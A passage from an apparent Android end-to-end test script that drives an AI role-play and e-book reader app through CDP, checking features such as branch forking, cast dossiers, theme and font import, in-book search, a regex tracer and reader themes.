        const nodes = Array.from(document.querySelectorAll('[data-testid="branch-tree-node"]'))
          .map((n) => n.textContent.trim());
        await window.__ubE2e.changePanel('memory');
        await window.__ubE2e.ready('memory-fact-item');
        const factCountInChild = document.querySelectorAll('[data-testid="memory-fact-item"]').length;
        return { nodes, factCountInChild };
      })()`);
      assert.equal(telemetry.chatHits, chatHitsBeforeFork, 'Local branch fork must NOT call any model');
      assert.ok(forkInfo.nodes.length >= 2, `Expected >= 2 branch tree nodes, got ${forkInfo.nodes.length}`);
      assert.ok(forkInfo.factCountInChild >= 1, 'Child branch did not inherit memory facts up to fork point');

      captureAndroidScreen('05-slice2-branch-memory.png');

      return `pending->repaired(铜钥匙→阿宁), branchTree=${forkInfo.nodes.length} nodes, zeroModelFork=OK`;
    });

    // -----------------------------------------------------------------------
    // Case 6: Slices 3/4/5 — Locked Cast Dossier, Inline Fate Dice, Zero-OOC Native Cinema Shot & YueJing Package Import
    // -----------------------------------------------------------------------
    await runCase('6. Slices 3/4/5: Cast Lock, Inline Fate Dice, Native Cinema Shot & YueJing Open Import', async () => {
      // Currently drawer is open from Case 5c on the child branch -> enable Fate Dice & add locked Cast Dossier
      const slice34Check = await cdp.evalJs(`(async () => {
        await window.__ubE2e.changePanel('mode');
        const fateToggle = document.querySelector('[data-testid="toggle-fate-dice"] input[type="checkbox"]');
        if (!fateToggle) throw new Error('toggle-fate-dice checkbox not found');
        fateToggle.scrollIntoView({ block: 'center' });
        if (!fateToggle.checked) fateToggle.click();
        await window.__ubE2e.sleep(150);

        await window.__ubE2e.changePanel('cast');
        await window.__ubE2e.tap('btn-new-cast');
        await window.__ubE2e.fill('input-cast-name', '沈青崖');
        await window.__ubE2e.fill('input-cast-role', '渡口提灯人');
        await window.__ubE2e.tap('cast-tab-appearance');
        await window.__ubE2e.fill('input-cast-hair', '乌黑高马尾');
        await window.__ubE2e.fill('input-cast-outfit', '藏青粗布长衫');
        await window.__ubE2e.tap('btn-add-cast');

        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="cast-dossier-item"]')?.textContent?.includes('沈青崖'),
          8000,
          'cast dossier 沈青崖 added',
        );

        // Close drawer & send a non-trivial action -> verifies single-request inline Fate Dice + Cast Lock
        await window.__ubE2e.closeSheet();
        await window.__ubE2e.sleep(250);

        const composer = document.querySelector('[data-testid="input-theater-action"]');
        window.__ubE2e.setReactValue(composer, '冒雨冲向渡口拦截乌篷船');
        await window.__ubE2e.sleep(150);
        document.querySelector('[data-testid="btn-send-action"]').click();

        const fateBadge = await window.__ubE2e.waitFor(
          () =>
            !document.querySelector('[data-testid="btn-abort-stream"]')
              ? document.querySelector('[data-testid="fate-outcome-badge"]')
              : null,
          15000,
          'fate outcome badge after turn',
        );

        // Trigger Zero-OOC Film Director Shot -> real Java UnboundBridge POST /v1/images/generations -> Directory.Data
        await window.__ubE2e.tap('btn-direct-shot', -1);
        await window.__ubE2e.tap('btn-shoot');

        const shotFig = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="turn-cinema-shot"] img')?.naturalWidth > 0
            && document.querySelector('[data-testid="turn-cinema-shot"] img'),
          45000,
          'inline turn-cinema-shot image',
        );
        return {
          fateBadgeText: fateBadge.textContent.trim(),
          shotImgSrcPrefix: (shotFig.getAttribute('src') || '').slice(0, 22),
        };
      })()`);

      assert.ok(slice34Check.fateBadgeText.length > 2, 'Fate outcome badge empty');
      assert.ok(telemetry.lastChatPrompt.includes('藏青粗布长衫'), 'Locked cast outfit missing from chat prompt');
      assert.ok(telemetry.lastChatPrompt.includes('命运因果单次合并判定'), 'Inline fate dice guidance missing from chat prompt');
      assert.ok(telemetry.imageHits >= 1, 'Host /v1/images/generations was not called by Java UnboundBridge');
      assert.ok(telemetry.lastImagePrompt.includes('沈青崖') && telemetry.lastImagePrompt.includes('藏青粗布长衫'), 'Director image prompt missing locked cast appearance/outfit');
      assert.ok(
        slice34Check.shotImgSrcPrefix.startsWith('blob:') ||
          slice34Check.shotImgSrcPrefix.startsWith('data:image/'),
        `Unexpected shot image src: ${slice34Check.shotImgSrcPrefix}`,
      );

      captureAndroidScreen('06-slice34-cinema-fate.png');

      // Slice 5: Import YueJing open package (`yuejing.production.v1`) in Settings
      const yjImportText = await cdp.evalJs(`(async () => {
        window.__ubE2e.clickTab('设置');
        await window.__ubE2e.tap('settings-vault-archive');
        const input = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="input-import-archive"]'),
          8000,
          'open archive file input',
        );
        const yjJson = JSON.stringify({
          format: 'yuejing.production.v1',
          world: { format: 'yuejing.world.v1', worldPrompt: 'Android 12 阅境开放包实测守则' },
          cinema: { style: '电影纸墨光影' },
        });
        const file = new File([new TextEncoder().encode(yjJson)], 'yj-open.json', { type: 'application/json' });
        const dt = new DataTransfer();
        dt.items.add(file);
        input.files = dt.files;
        input.dispatchEvent(new Event('change', { bubbles: true }));
        const resEl = await window.__ubE2e.waitFor(
          () => {
            const el = document.querySelector('[data-testid="archive-import-result"]');
            return el && el.textContent?.includes('yuejing.production.v1') ? el : null;
          },
          10000,
          'YueJing open package import notice',
        );
        return resEl.textContent.trim();
      })()`);

      assert.match(yjImportText, /yuejing\.production\.v1/, `Unexpected YueJing import notice: ${yjImportText}`);
      return `fate=${slice34Check.fateBadgeText}, imageHits=${telemetry.imageHits}, yjImport=OK`;
    });

    // -----------------------------------------------------------------------
    // Case 7: M3 — Reader In-Book Search, Deduplicated Bookmarks & SillyTavern Theme Import
    // -----------------------------------------------------------------------
    await runCase('7. M3: Reader In-Book Search, Deduplicated Bookmarks & ST Theme Import', async () => {
      // 7a. Import SillyTavern theme JSON in Settings (we are already on Settings from Case 6)
      const themeResult = await cdp.evalJs(`(async () => {
        await window.__ubE2e.tap('settings-back');
        await window.__ubE2e.tap('settings-appearance');
        const input = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="input-import-theme"]'),
          8000,
          'theme import file input',
        );
        const stJson = JSON.stringify({
          name: '安卓酒馆暖纸',
          main_text_color: '#1F1D1A',
          quote_text_color: '#A64B3A',
          chat_tint_color: '#F4F3EE',
          custom_css: '/* android12-st-theme */',
        });
        const file = new File([new TextEncoder().encode(stJson)], 'st-paper.json', { type: 'application/json' });
        const dt = new DataTransfer();
        dt.items.add(file);
        input.files = dt.files;
        input.dispatchEvent(new Event('change', { bubbles: true }));
        const notice = await window.__ubE2e.waitFor(
          () => {
            const el = document.querySelector('[data-testid="theme-import-result"]');
            return el && el.textContent?.includes('安卓酒馆暖纸') ? el : null;
          },
          8000,
          'ST theme import notice',
        );
        return notice.textContent.trim();
      })()`);
      assert.match(themeResult, /安卓酒馆暖纸/, `Unexpected ST theme import notice: ${themeResult}`);

      // 7b. Open TXT book on Bookshelf -> add deduplicated bookmark + in-book search -> jump -> return!
      const readerM3 = await cdp.evalJs(`(async () => {
        window.__ubE2e.clickTab('书架');
        await window.__ubE2e.waitFor(
          () => document.querySelectorAll('[data-testid="book-card"]').length >= 2,
          8000,
          'bookshelf cards',
        );
        const txtCard = Array.from(document.querySelectorAll('[data-testid="book-card"]'))
          .find((el) => el.textContent?.includes('青石夜录'));
        if (!txtCard) throw new Error('TXT book card 青石夜录 not found');
        txtCard.querySelector('[data-testid="btn-open-book"]').click();

        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="txt-reader-content"]'),
          8000,
          'TXT reader content',
        );
        document.querySelector('[data-testid="btn-toggle-reader-hud"]').click();
        await window.__ubE2e.sleep(250);
        document.querySelector('[data-testid="btn-toggle-toc"]').click();
        await window.__ubE2e.sleep(250);

        // Bookmarks add & dedup
        document.querySelector('[data-testid="reader-tab-bookmarks"]').click();
        await window.__ubE2e.sleep(200);
        document.querySelector('[data-testid="btn-add-bookmark"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelectorAll('[data-testid="bookmark-item"]').length === 1,
          5000,
          'first bookmark added',
        );
        document.querySelector('[data-testid="btn-add-bookmark"]').click();
        await window.__ubE2e.sleep(300);
        const bmCountAfterDup = document.querySelectorAll('[data-testid="bookmark-item"]').length;

        // In-book search for "风声渐急" (in Chapter 2) -> click hit -> jump to Chapter 2
        document.querySelector('[data-testid="reader-tab-search"]').click();
        await window.__ubE2e.sleep(200);
        const searchInput = document.querySelector('[data-testid="input-book-search"]');
        window.__ubE2e.setReactValue(searchInput, '风声渐急');
        await window.__ubE2e.sleep(100);
        document.querySelector('[data-testid="btn-submit-book-search"]').click();
        const hitBtn = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="book-search-hit"]'),
          5000,
          'book search hit',
        );
        const hitText = hitBtn.textContent.trim();
        hitBtn.click();
        await window.__ubE2e.sleep(400);
        const footerAfterJump = document.querySelector('[data-testid="reader-footer-bar"]')?.textContent?.trim() || '';

        // Open HUD & click 回到搜索前 -> returns to Chapter 1
        document.querySelector('[data-testid="btn-toggle-reader-hud"]').click();
        const retBtn = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="btn-return-from-search"]'),
          5000,
          'return from search button',
        );
        retBtn.click();
        await window.__ubE2e.sleep(400);
        const footerAfterReturn = document.querySelector('[data-testid="reader-footer-bar"]')?.textContent?.trim() || '';

        return { bmCountAfterDup, hitText, footerAfterJump, footerAfterReturn };
      })()`);

      assert.equal(readerM3.bmCountAfterDup, 1, `Bookmark dedup failed: count=${readerM3.bmCountAfterDup}`);
      assert.ok(readerM3.footerAfterJump.includes('第二章'), `Did not jump to Chapter 2: ${readerM3.footerAfterJump}`);
      assert.ok(readerM3.footerAfterReturn.includes('第一章'), `Did not return to Chapter 1: ${readerM3.footerAfterReturn}`);
      return `stTheme=OK, bmDedup=1, searchJump=Ch2->ReturnCh1`;
    });

    // -----------------------------------------------------------------------
    // Case 8: M3 Deep Polish — Native Font Store, Auto-Read Pill, Tabbed Drawer & Group Speaker
    // -----------------------------------------------------------------------
    await runCase('8. M3 Deep Polish: Custom Font Store, Auto-Read Pill, Tabbed Drawer & Group Speaker', async () => {
      // 8a. Currently in TXT Reader (from Case 7b) -> open HUD -> Fonts panel -> import minimal TTF -> verify applied & reset + Auto-Read pill
      const readerPolish = await cdp.evalJs(`(async () => {
        document.querySelector('[data-testid="btn-toggle-reader-hud"]').click();
        await window.__ubE2e.sleep(250);
        document.querySelector('[data-testid="btn-open-typography"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="reader-fonts-panel"]'),
          5000,
          'reader fonts panel inside typography sheet',
        );
        const fontInput = document.querySelector('[data-testid="input-import-font"]');
        const ttfBytes = new Uint8Array([
          0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x00, 0x10, 0x00, 0x00, 0x00, 0x00,
          0x68, 0x65, 0x61, 0x64, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x1c,
        ]);
        const dt = new DataTransfer();
        dt.items.add(new File([ttfBytes], 'Android12_TestFont.ttf', { type: 'font/ttf' }));
        fontInput.files = dt.files;
        fontInput.dispatchEvent(new Event('change', { bubbles: true }));

        await window.__ubE2e.waitFor(
          () => document.querySelectorAll('[data-testid="user-font-item"]').length === 1,
          8000,
          'imported user font item',
        );
        const appliedFamily = await window.__ubE2e.waitFor(
          () => {
            const f = document.querySelector('article.ub-txt-article')?.getAttribute('data-custom-font') || '';
            return f.startsWith('ub_font_') ? f : null;
          },
          5000,
          'applied custom font attribute',
        );

        // Follow book font reset
        document.querySelector('[data-testid="btn-font-follow-book"]').click();
        await window.__ubE2e.waitFor(
          () => (document.querySelector('article.ub-txt-article')?.getAttribute('data-custom-font') || '') === '',
          5000,
          'font reset to follow book',
        );
        const resetFamily = document.querySelector('article.ub-txt-article')?.getAttribute('data-custom-font') || '';

        // Close typography sheet -> toggle HUD -> start Auto-Read pill -> stop
        document.querySelector('[data-testid="btn-close-typography-sheet"]').click();
        await window.__ubE2e.sleep(150);
        document.querySelector('[data-testid="btn-toggle-reader-hud"]').click();
        await window.__ubE2e.sleep(200);
        document.querySelector('[data-testid="btn-reader-autoread"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="reader-autoread-pill"]'),
          5000,
          'auto-read floating pill',
        );
        const pillVisible = Boolean(document.querySelector('[data-testid="reader-autoread-pill"]'));
        document.querySelector('[data-testid="btn-autoread-stop"]').click();
        await window.__ubE2e.sleep(150);

        // Return to Bookshelf
        document.querySelector('[aria-label="返回书架"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="book-reading-ribbon"]'),
          5000,
          'bookshelf hardcover reading ribbon',
        );
        return { appliedFamily, resetFamily, pillVisible };
      })()`);

      assert.ok(readerPolish.appliedFamily.startsWith('ub_font_'), `Font not applied: ${readerPolish.appliedFamily}`);
      assert.equal(readerPolish.resetFamily, '', `Font reset failed: ${readerPolish.resetFamily}`);
      assert.equal(readerPolish.pillVisible, true, 'Auto-read pill did not appear');

      // 8b. Go to Theater -> enable Group Chat Mode explicitly (Plan A), verify Group Speaker Strip (沈青崖 exists from Case 6), cycle speaker, tabbed drawer & inline localVar add
      const theaterPolish = await cdp.evalJs(`(async () => {
        window.__ubE2e.clickTab('剧场');
        if (!document.querySelector('[data-testid="group-speaker-strip"]')) {
          await window.__ubE2e.openPanel('mode');
          const grpToggle = document.querySelector('[data-testid="toggle-group-chat-mode"] input[type="checkbox"]') || document.querySelector('[data-testid="toggle-group-chat-mode"]');
          if (grpToggle && !grpToggle.checked) {
            grpToggle.scrollIntoView({ block: 'center' });
            grpToggle.click();
            await window.__ubE2e.sleep(150);
          }
          await window.__ubE2e.closeSheet();
        }
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="group-speaker-strip"]'),
          8000,
          'group speaker strip',
        );
        document.querySelector('[data-testid="btn-cycle-speaker"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="speaker-chip"].is-active')?.textContent?.includes('沈青崖'),
          5000,
          'speaker selection committed to native storage',
        );
        const activeChipText = document.querySelector('[data-testid="speaker-chip"].is-active')?.textContent?.trim() || '';

        // Open Theater Drawer -> test Tab filtering & live variable add
        await window.__ubE2e.tap('btn-open-theater-drawer');
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="drawer-tab-session"]'),
          5000,
          'drawer tab session',
        );
        document.querySelector('[data-testid="drawer-tab-session"]').click();
        await window.__ubE2e.sleep(150);
        const castHiddenOnSessionTab = !document.querySelector('[data-testid="cast-dossier-section"]');

        let keyIn = document.querySelector('[data-testid="input-var-key"]');
        if (!keyIn) {
          const toggleBtn = document.querySelector('[data-testid="btn-toggle-var-editor"]');
          if (toggleBtn) {
            toggleBtn.scrollIntoView({ block: 'center' });
            toggleBtn.click();
            await window.__ubE2e.sleep(150);
          }
          keyIn = document.querySelector('[data-testid="input-var-key"]');
        }
        const valIn = document.querySelector('[data-testid="input-var-val"]');
        keyIn.scrollIntoView({ block: 'center' });
        window.__ubE2e.setReactValue(keyIn, 'emu_scene');
        window.__ubE2e.setReactValue(valIn, '夜雨渡口');
        await window.__ubE2e.sleep(100);
        document.querySelector('[data-testid="btn-add-var"]').click();
        await window.__ubE2e.waitFor(
          () => Array.from(document.querySelectorAll('[data-testid="session-var-pill"]'))
            .some((el) => el.textContent?.includes('emu_scene=夜雨渡口')),
          5000,
          'added live var emu_scene=夜雨渡口',
        );

        // Close drawer to capture clean screenshot of Theater with Group Speaker Strip!
        await window.__ubE2e.closeSheet();
        await window.__ubE2e.sleep(250);
        return { activeChipText, castHiddenOnSessionTab };
      })()`);

      assert.ok(theaterPolish.activeChipText.includes('沈青崖'), `Cycle speaker did not select 沈青崖: ${theaterPolish.activeChipText}`);
      assert.equal(theaterPolish.castHiddenOnSessionTab, true, 'Drawer tab filtering did not hide cast section on session tab');

      captureAndroidScreen('07-m3-polish-theater.png');
      return `font=OK, autoReadPill=OK, speaker=${theaterPolish.activeChipText}, drawerTabs=OK, liveVar=OK`;
    });

    // -----------------------------------------------------------------------
    // Case 9: YueJing 95% Parity — Celestial 3-Palette, Hand-Fan Deck, Regex Tracer, DataBank & Request Log
    // -----------------------------------------------------------------------
    await runCase('9. YueJing 95% Parity: 3-Palette Celestial UI, Hand-Fan Deck, Regex Tracer, DataBank & Request Log', async () => {
      // 9a. Open Hand-Fan Character Deck on Theater -> capture 08-character-deck.png -> close
      const deckOk = await cdp.evalJs(`(async () => {
        const deckBtn = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="btn-open-character-deck"]'),
          5000,
          'open character deck button',
        );
        deckBtn.click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="character-deck-overlay"]'),
          5000,
          'character deck overlay',
        );
        await window.__ubE2e.sleep(250);
        return document.querySelector('[data-testid="deck-focused-detail"]')?.textContent?.includes('沈青崖') ?? false;
      })()`);
      assert.equal(deckOk, true, 'Hand-Fan Character Deck did not display 沈青崖');
      captureAndroidScreen('08-character-deck.png');

      // 9b. Close Deck -> verify Request Log & DataBank & Recap in Drawer -> Regex Tracer in Tavern -> Ink Night Bookshelf
      const paritySummary = await cdp.evalJs(`(async () => {
        document.querySelector('[data-testid="btn-close-deck"]').click();
        await window.__ubE2e.sleep(150);

        await window.__ubE2e.tap('btn-open-theater-drawer');
        await window.__ubE2e.tap('btn-menu-open-log-center');
        await window.__ubE2e.ready('request-log-center');
        await window.__ubE2e.waitFor(
          () => document.querySelectorAll('[data-testid="request-log-item"]').length >= 1,
          5000,
          'request-log-item in RequestLogCenter',
        );
        const reqLogCount = document.querySelectorAll('[data-testid="request-log-item"]').length;
        window.__ubE2e.clickTab('剧场');
        await window.__ubE2e.sleep(200);
        await window.__ubE2e.openPanel('bank');
        const dbTitle = await window.__ubE2e.ready('input-databank-title');
        const dbContent = document.querySelector('[data-testid="input-databank-content"]');
        dbTitle.scrollIntoView({ block: 'center' });
        window.__ubE2e.setReactValue(dbTitle, '安卓资料库测试');
        window.__ubE2e.setReactValue(dbContent, '渡口夜雨规矩：提灯问路不拔刀。');
        await window.__ubE2e.sleep(100);
        document.querySelector('[data-testid="btn-add-databank"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelectorAll('[data-testid="databank-item"]').length >= 1,
          5000,
          'databank item added',
        );

        await window.__ubE2e.closeSheet();
        await window.__ubE2e.sleep(200);

        // Tavern Hub Regex Tracer
        window.__ubE2e.clickTab('工坊');
        const listToggle = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="workshop-view-list"]'),
          6000,
          'workshop-view-list toggle',
        );
        if (listToggle.getAttribute('aria-pressed') !== 'true') {
          listToggle.click();
          await window.__ubE2e.sleep(120);
        }
        await window.__ubE2e.tap('workshop-regex');
        await window.__ubE2e.tap('new-regex');
        const rxName = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="input-regex-name"]'),
          6000,
          'regex name input',
        );
        rxName.scrollIntoView({ block: 'center' });
        window.__ubE2e.setReactValue(rxName, '清标签');
        window.__ubE2e.setReactValue(document.querySelector('[data-testid="input-regex-find"]'), '/\\\\[测\\\\]/g');
        await window.__ubE2e.tap('btn-add-regex');
        await window.__ubE2e.waitFor(
          () => window.__ubE2e.all('tavern-regex-item').some((row) => row.textContent.includes('清标签')),
          10000,
          'SQLite rule visible after workspace refresh',
        );
        await window.__ubE2e.tap('open-trace');
        await window.__ubE2e.fill('input-regex-test-sample', '[测]夜雨微凉');
        await window.__ubE2e.tap('btn-run-regex-trace');
        const traceEl = await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="regex-trace-result"]'),
          5000,
          'regex trace result',
        );
        const traceText = traceEl.textContent.trim();

        // Switch to Bookshelf & switch to 墨夜 (ink-night) palette to inspect dark Celestial Folio UI!
        window.__ubE2e.clickTab('书架');
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="hero-book-card"]'),
          6000,
          'bookshelf hero card',
        );
        const themeBtn = document.querySelector('[data-testid="btn-quick-theme-toggle"]');
        // paper -> clear -> ink-night
        themeBtn.click();
        await window.__ubE2e.sleep(150);
        themeBtn.click();
        await window.__ubE2e.sleep(500);
        const activeTheme = document.documentElement.getAttribute('data-theme');
        return { reqLogCount, traceText, activeTheme };
      })()`);

      assert.ok(paritySummary.reqLogCount >= 1, `Expected >= 1 request log item, got ${paritySummary.reqLogCount}`);
      assert.ok(paritySummary.traceText.includes('最终结果：夜雨微凉'), `Regex tracer mismatch: ${paritySummary.traceText}`);
      assert.ok(paritySummary.traceText.includes('[命中] 清标签'), `Missing trace step: ${paritySummary.traceText}`);
      assert.equal(paritySummary.activeTheme, 'ink-night', `Expected ink-night theme, got ${paritySummary.activeTheme}`);

      captureAndroidScreen('09-ink-night-bookshelf.png');
      return `deck=OK, reqLogs=${paritySummary.reqLogCount}, dataBank=OK, regexTracer=OK, theme=${paritySummary.activeTheme}`;
    });

    // -----------------------------------------------------------------------
    // Case 10: Stage 1 Visual & Reader Polish (Deduplication, Single Header, Independent Paper Themes, Live Preview & TXT Encoding Sheet)
    // -----------------------------------------------------------------------
    await runCase('10. Stage 1 Polish: Single Header, Deduplicated Shelf, Independent Reader Paper Themes & Encoding Sheet', async () => {
      const stage1Shelf = await cdp.evalJs(`(async () => {
        // Switch ink-night -> paper (柔雾) to inspect light shelf too
        const themeBtn = document.querySelector('[data-testid="btn-quick-theme-toggle"]');
        themeBtn.click();
        await window.__ubE2e.sleep(500);
        const lightTheme = document.documentElement.getAttribute('data-theme');
        const topbarCount = document.querySelectorAll('.ub-topbar').length;
        const brandMarkCount = document.querySelectorAll('.ub-brand-mark').length;
        const bookCardCount = document.querySelectorAll('[data-testid="book-card"]').length;
        const nakedRemoveBtns = Array.from(document.querySelectorAll('button')).filter(
          (b) => b.textContent?.trim() === '移除',
        ).length;
        const shellScrollTop = document.querySelector('.ub-shell')?.scrollTop ?? -1;
        const mainScrollTop = document.querySelector('.ub-main')?.scrollTop ?? -1;
        const noHorizontalOverflow =
          document.documentElement.scrollWidth <= document.documentElement.clientWidth;
        return {
          lightTheme,
          topbarCount,
          brandMarkCount,
          bookCardCount,
          nakedRemoveBtns,
          shellScrollTop,
          mainScrollTop,
          noHorizontalOverflow,
        };
      })()`);

      assert.equal(stage1Shelf.lightTheme, 'paper', `Expected paper theme, got ${stage1Shelf.lightTheme}`);
      assert.equal(stage1Shelf.topbarCount, 0, 'Legacy duplicate .ub-topbar must be removed');
      assert.equal(stage1Shelf.brandMarkCount, 1, `Expected exactly 1 brand mark, got ${stage1Shelf.brandMarkCount}`);
      assert.equal(stage1Shelf.bookCardCount, 2, `Expected strictly 2 deduplicated book-cards, got ${stage1Shelf.bookCardCount}`);
      assert.equal(stage1Shelf.nakedRemoveBtns, 0, 'Bookshelf rows must not expose naked 移除 buttons');
      assert.equal(stage1Shelf.shellScrollTop, 0, `Shell scrollTop drifted: ${stage1Shelf.shellScrollTop}`);
      assert.equal(stage1Shelf.mainScrollTop, 0, `Main tab scrollTop was not reset on tab switch: ${stage1Shelf.mainScrollTop}`);
      assert.equal(stage1Shelf.noHorizontalOverflow, true, 'Horizontal overflow detected on Android 12 Bookshelf');
      captureAndroidScreen('10a-stage1-paper-bookshelf.png');

      // Open TXT book -> open Typography sheet -> verify live preview & switch to independent Night paper theme -> capture screenshot -> open TXT encoding sheet -> return to shelf & assert App theme stays paper
      const readerStage1 = await cdp.evalJs(`(async () => {
        const cards = Array.from(document.querySelectorAll('[data-testid="book-card"]'));
        const txtCard = cards.find((c) => !c.textContent.includes('雾中旧录')) || cards[0];
        txtCard.querySelector('[data-testid="btn-open-book"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="txt-reader-content"]'),
          6000,
          'TXT reader opened for stage 1 check',
        );
        document.querySelector('[data-testid="btn-toggle-reader-hud"]').click();
        await window.__ubE2e.sleep(200);
        document.querySelector('[data-testid="btn-open-typography"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="reader-typography-preview"]'),
          5000,
          'reader typography preview card',
        );
        const sage = document.querySelector('[data-testid="reader-paper-theme-sage"]');
        const preview = document.querySelector('[data-testid="reader-typography-preview"]');
        const swatch = sage.querySelector('.ub-rd-theme-swatch');
        sage.click();
        await window.__ubE2e.waitFor(
          () => sage.getAttribute('aria-checked') === 'true' &&
            preview.textContent.includes('松绿') &&
            getComputedStyle(preview).backgroundColor === getComputedStyle(swatch).backgroundColor,
          5000, 'sage swatch and typography preview',
        );
        await document.fonts.ready;
        await new Promise(resolve => requestAnimationFrame(() => requestAnimationFrame(resolve)));
        const sageAttr = document.querySelector('[data-testid="book-reader-view"]')?.getAttribute('data-reader-theme');
        return { sageAttr };
      })()`);
      assert.equal(readerStage1.sageAttr, 'sage', `Expected sage reader theme, got ${readerStage1.sageAttr}`);
      // Android may present the previous frame after the DOM has changed. Poll
      // only the real screenshot. Never repeat the tap or alter the paper.
      const paintDeadline = Date.now() + 5000;
      let sagePreview = false;
      let frames = 0;
      do {
        const file = captureAndroidScreen('10b-stage1-reader-typography-sage.png');
        const png = fs.readFileSync(file).toString('base64');
        frames++;
        sagePreview = await cdp.evalJs(`(${checkReaderPaint.toString()})(${JSON.stringify(png)})`);
      } while (!sagePreview && Date.now() < paintDeadline);
      assert.ok(sagePreview, 'Captured reader preview still shows the previous paper');

      const readerEndCheck = await cdp.evalJs(`(async () => {
        document.querySelector('[data-testid="reader-paper-theme-night"]').click();
        await window.__ubE2e.sleep(200);
        const nightAttr = document.querySelector('[data-testid="book-reader-view"]')?.getAttribute('data-reader-theme');
        document.querySelector('[data-testid="btn-close-typography-sheet"]').click();
        await window.__ubE2e.sleep(150);

        document.querySelector('[data-testid="btn-toggle-reader-hud"]').click();
        await window.__ubE2e.sleep(150);
        document.querySelector('[data-testid="btn-open-encoding"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="txt-encoding-preview"]'),
          5000,
          'TXT encoding sheet preview',
        );
        const encodingPreviewLen = (
          document.querySelector('[data-testid="txt-encoding-preview"]')?.textContent || ''
        ).trim().length;
        document.querySelector('[data-testid="btn-close-encoding-sheet"]').click();
        await window.__ubE2e.sleep(150);

        document.querySelector('[aria-label="返回书架"]').click();
        await window.__ubE2e.waitFor(
          () => document.querySelector('[data-testid="bookshelf-count"]'),
          5000,
          'returned to bookshelf',
        );
        const appThemeAfterExit = document.documentElement.getAttribute('data-theme');
        return { nightAttr, encodingPreviewLen, appThemeAfterExit };
      })()`);

      assert.equal(readerEndCheck.nightAttr, 'night', 'Reader night theme did not apply');
      assert.ok(readerEndCheck.encodingPreviewLen > 4, 'TXT encoding live preview was empty');
      assert.equal(
        readerEndCheck.appThemeAfterExit,
        'paper',
        `Reader theme leaked into App theme: got ${readerEndCheck.appThemeAfterExit}`,
      );
      return `singleHeader=OK, dedupBooks=2, readerThemes=sage+night, sageScreenshot=OK (frames=${frames}), appThemePreserved=paper`;
    });

    // -----------------------------------------------------------------------
    // Stage 2 must finish before checking the full WebView exception list.
    await runStage2Native({ cdp, runCase, telemetry, captureAndroidScreen });

    await runStage3Native({cdp,runCase,telemetry,captureAndroidScreen,adbPath,serial,shotsDir});

    await runLargeBooks({cdp,runCase,captureAndroidScreen,shotsDir,adbPath,serial});
    await runStage4({cdp,runCase,captureAndroidScreen,shotsDir,lanBaseUrl,telemetry});

    // -----------------------------------------------------------------------
    // Case 21: Stage 5A Visual Foundation, Offline Noto Serif SC, Sliding Dock & Native Haptics/Foley
    // -----------------------------------------------------------------------
    await runCase('21. Stage 5A: Zero Celestial Clutter, Offline Noto Serif SC, Sliding Dock & Native Haptics/Foley', async () => {
      const s5a = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 5000, label = 'condition') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const val = fn();
            if (val) return val;
            await sleep(50);
          }
          throw new Error('Timed out waiting for ' + label);
        };
        document.querySelector('[data-testid="tab-bookshelf"]')?.click();
        await sleep(340);
        const celestialCount = document.querySelectorAll('.ub-celestial-backdrop').length;
        const placeholderJargon = (document.body.textContent || '').includes('文字占位');
        await document.fonts.ready;
        const serifVar = getComputedStyle(document.documentElement)
          .getPropertyValue('--ub-font-serif')
          .trim();
        const dockPill = await waitFor(
          () => document.querySelector('[data-testid="mobile-dock-pill"]'),
          5000,
          'mobile-dock-pill',
        );
        const dockStartX = dockPill.getBoundingClientRect().x;

        document.querySelector('[data-testid="tab-settings"]')?.click();
        await waitFor(
          () => dockPill.getBoundingClientRect().x > dockStartX + 120,
          4000,
          'mobile-dock-pill glide',
        );
        const dockEndX = dockPill.getBoundingClientRect().x;
        const oldSloganCount = document.querySelectorAll('.pref-paper').length;
        return { celestialCount, placeholderJargon, serifVar, dockStartX, dockEndX, oldSloganCount };
      })()`);

      assert.equal(s5a.celestialCount, 0, 'Celestial backdrop clutter must be completely removed');
      assert.equal(s5a.placeholderJargon, false, 'Developer jargon 文字占位 must not appear');
      assert.ok(s5a.serifVar.includes('Noto Serif SC Variable'), `Missing offline Noto Serif SC in --ub-font-serif: ${s5a.serifVar}`);
      assert.ok(s5a.dockEndX > s5a.dockStartX + 120, `Mobile sliding dock pill did not glide: ${s5a.dockStartX} -> ${s5a.dockEndX}`);
      assert.equal(s5a.oldSloganCount, 0, 'Old AI slogan banner .pref-paper must be removed');

      // Open Appearance -> switch to paper (柔雾) -> exercise Haptics, Foley preview & Reduced Motion -> capture Android screenshots
      const paperChecks = await cdp.evalJs(`(async () => {
        const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
        const waitFor = async (fn, ms = 5000, label = 'condition') => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const val = fn();
            if (val) return val;
            await sleep(50);
          }
          throw new Error('Timed out waiting for ' + label);
        };
